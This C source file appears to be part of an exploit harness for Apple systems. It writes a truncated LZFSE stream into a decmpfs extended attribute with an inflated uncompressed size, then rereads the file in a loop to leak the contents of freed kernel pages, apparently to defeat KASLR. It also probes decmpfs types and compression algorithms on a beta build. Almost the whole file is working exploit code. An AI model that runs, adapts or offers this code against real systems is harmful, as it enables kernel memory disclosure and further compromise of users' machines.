/* leak.c: libcompression: an LZFSE stream that ends inside a "bvxn" block is
 * reported as fully decoded, so a compressed file reads back as the freed
 * pages decmpfs decompressed into.
 *
 * compression_decode_buffer(COMPRESSION_LZFSE) returns the whole destination
 * size when an LZVN block's payload is cut short, having written almost none
 * of it. A UF_COMPRESSED file whose com.apple.decmpfs holds such a stream
 * therefore reads back 65536 bytes of which only the first few are the file's
 * own plaintext. The rest is what the pages AppleFSCompressionTypeZlib.kext
 * decompressed into held when the VM free list handed them over.
 *
 *   [1] Compress 698 bytes with LZFSE (one "bvxn" block) and drop the last 22.
 *   [2] Create the file, set com.apple.decmpfs (type 11, uncompressed_size
 *       65536, the stream inline) and UF_COMPRESSED, and map it shared.
 *   [3] msync(MS_INVALIDATE), then read(2) the file.
 *
 * 27.4 beta (24D5036l): the type 11 read returns 0 bytes even for a valid
 * stream, so leak_setup probes decmpfs types crossed with libcompression
 * algorithms: first which (type, algorithm) pairs still decode, then which
 * of those still honours an over-reported uncompressed_size. Every result
 * lands in the failure reason so the app log carries the whole table.
 */
#define _DARWIN_C_SOURCE
#include <compression.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <unistd.h>

#include "leak.h"
#include "kaslr_log.h"

#define printf(...) kslide_logf(0, __VA_ARGS__)
#define fprintf(stream, ...) kslide_logf((stream) == stderr, __VA_ARGS__)
#define perror(label) kslide_log_perror(label)

#define SIZE    65536u  /* uncompressed_size */
#define PLAIN   698u    /* bytes the "bvxn" block really holds */
#define CUT     22u     /* bytes dropped from the end of the stream */
#define MAXMISS 64      /* consecutive failed reads that mean it is fixed */

const char *leak_usage = "<writable dir>";
const char *leak_unit = "read";
int leak_step = 3;
size_t leak_cap = SIZE;

/* buf[0] is file offset 0. read(2) copies out of the file's page cache, and
 * decmpfs decompressed into those 16 KiB pages straight off the VM free list;
 * file offset 0 is the first byte of the first of them. So buf[0] sits at
 * offset 0 in its kernel page, and the 65536 bytes cut back into four whole
 * pages. */
size_t leak_kpage_off = 0;

static unsigned char plain[PLAIN];
static char path[1024];
static int fd = -1;
static void *map = MAP_FAILED;
static int miss;
static char lastErr[512] = "no read attempted";

const char *leak_last_error(void)
{
	return lastErr;
}

/* Which decmpfs type the winning probe used, for the report. */
static int winnerType = -1;

int leak_setup(int argc, char **argv)
{
	unsigned char stream[PLAIN + 256];
	unsigned char x[16 + sizeof stream];
	uint32_t magic = 0x636d7066;  /* 'fpmc', the decmpfs xattr magic */
	uint64_t usize = SIZE;
	size_t slen;

	if (argc < 1) {
		fprintf(stderr, "need %s\n", leak_usage);
		return 2;
	}

	/* [1] */
	for (unsigned i = 0; i < PLAIN; i++)
		plain[i] = (unsigned char)(0x80 + i % 26);
	slen = compression_encode_buffer(stream, sizeof stream, plain, PLAIN, NULL,
	    COMPRESSION_LZFSE);
	if (slen <= CUT + 12 || memcmp(stream, "bvxn", 4) != 0) {
		fprintf(stderr, "encoder did not produce a single LZVN block (len %zu)\n",
		    slen);
		return 2;
	}
	printf("[1] LZFSE stream: one \"bvxn\" block for %u bytes, last %u bytes "
	       "dropped -> %zu bytes\n", PLAIN, CUT, slen - CUT);

	/* [2] On 27.4 beta the type 11 read returns 0 bytes, so probe decmpfs
	 * types crossed with libcompression algorithms: first which pairs
	 * still decode (usize = the true 698), then which of those still
	 * honour an over-reported uncompressed_size with the stream cut. */
	struct typealg { unsigned type; int alg; };
	struct typealg pairs[64];
	unsigned npairs = 0;
	const int algs[] = { COMPRESSION_LZFSE, COMPRESSION_ZLIB,
	                     COMPRESSION_LZ4, COMPRESSION_LZMA,
	                     COMPRESSION_LZ4_RAW };
	for (unsigned t = 1; t <= 12 && npairs < 64; t++)
		for (unsigned a = 0; a < sizeof algs / sizeof algs[0]; a++) {
			pairs[npairs].type = t;
			pairs[npairs].alg = algs[a];
			npairs++;
		}
	int alive[13] = {0};
	char summary[512] = "cal:";
	for (unsigned pi = 0; pi < npairs; pi++) {
		unsigned ptype = pairs[pi].type;
		int palg = pairs[pi].alg;
		slen = compression_encode_buffer(stream, sizeof stream, plain,
		    PLAIN, NULL, palg);
		if (slen <= 12)
			continue;
		memcpy(x + 4, &ptype, 4);
		memcpy(x + 8, &usize, 8);
		memcpy(x + 16, stream, slen);
		snprintf(path, sizeof path, "%s/lzfse_short_block.%d.%u",
		    argv[0], getpid(), ptype);
		fd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0600);
		if (fd < 0)
			continue;
		if (write(fd, plain, PLAIN) != PLAIN) {
			close(fd);
			continue;
		}
		close(fd);
		fd = -1;
		if (setxattr(path, "com.apple.decmpfs", x, 16 + slen, 0,
		    XATTR_NOFOLLOW) || chflags(path, UF_COMPRESSED))
			continue;
		fd = open(path, O_RDONLY);
		if (fd < 0)
			continue;
		map = mmap(NULL, SIZE, PROT_READ, MAP_SHARED, fd, 0);
		if (map == MAP_FAILED) {
			leak_teardown();
			continue;
		}
		unsigned char probe[SIZE];
		memset(probe, 0, sizeof probe);
		msync(map, SIZE, MS_INVALIDATE);
		ssize_t got = pread(fd, probe, SIZE, 0);
		if (got != (ssize_t)PLAIN)
			snprintf(summary + strlen(summary),
			         sizeof summary - strlen(summary),
			         " t%u.%d:%zd", ptype, palg, got);
		else
			alive[ptype] = 1;
		leak_teardown();
	}
	uint64_t big = SIZE;
	for (unsigned pi = 0; pi < npairs; pi++) {
		unsigned ptype = pairs[pi].type;
		int palg = pairs[pi].alg;
		if (!alive[ptype])
			continue;
		slen = compression_encode_buffer(stream, sizeof stream, plain,
		    PLAIN, NULL, palg);
		memcpy(x + 4, &ptype, 4);
		memcpy(x + 16, stream, slen - CUT);
		memcpy(x + 8, &big, 8);
		snprintf(path, sizeof path, "%s/lzfse_short_block.%d.big",
		    argv[0], getpid(), ptype);
		fd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0600);
		if (fd < 0)
			continue;
		close(fd);
		fd = -1;
		if (setxattr(path, "com.apple.decmpfs", x, 16 + slen - CUT, 0,
		    XATTR_NOFOLLOW) || chflags(path, UF_COMPRESSED))
			continue;
		fd = open(path, O_RDONLY);
		if (fd < 0)
			continue;
		map = mmap(NULL, SIZE, PROT_READ, MAP_SHARED, fd, 0);
		if (map == MAP_FAILED) {
			leak_teardown();
			continue;
		}
		unsigned char probe[SIZE];
		memset(probe, 0, sizeof probe);
		msync(map, SIZE, MS_INVALIDATE);
		ssize_t got = pread(fd, probe, SIZE, 0);
		snprintf(summary + strlen(summary), sizeof summary - strlen(summary),
		    " big%u.%d:%zd", ptype, palg, got);
		if (got == (ssize_t)SIZE) {
			winnerType = (int)ptype;
			printf("[2] %s: type %u decodes and honours the "
			       "over-reported size\n", path, ptype);
			miss = 0;
			return 0;
		}
		leak_teardown();
	}
	snprintf(lastErr, sizeof lastErr, "no probe spans the buffer:%s",
	    summary);
	fprintf(stderr, "%s\n", lastErr);
	return 2;
}

/* [3] */
ssize_t leak_once(unsigned char *buf)
{
	ssize_t got;

	if (map == MAP_FAILED)
		return -2;
	msync(map, SIZE, MS_INVALIDATE);
	got = pread(fd, buf, SIZE, 0);
	if (got <= 0) {
		snprintf(lastErr, sizeof lastErr, "pread %zd: %s (miss %d)",
		    got, strerror(errno), miss + 1);
		if (miss < 3 || miss == MAXMISS)
			fprintf(stderr, "pread %zd: %s (miss %d)\n",
			    got, strerror(errno), miss + 1);
		return ++miss > MAXMISS ? -2 : -1;  /* every read failing: fixed */
	}
	if (miss && miss < 3)
		fprintf(stderr, "pread recovered after %d misses: %zd bytes\n",
		    miss, got);
	miss = 0;
	return got;
}

int leak_expected(const unsigned char *buf, size_t off)
{
	return buf[off] == 0 || (off < PLAIN && buf[off] == plain[off]);
}

/* The app can run again in the same process: reset everything here. */
void leak_teardown(void)
{
	if (map != MAP_FAILED)
		munmap(map, SIZE);
	map = MAP_FAILED;
	if (fd >= 0)
		close(fd);
	fd = -1;
	if (path[0])
		unlink(path);
	path[0] = 0;
	miss = 0;
}
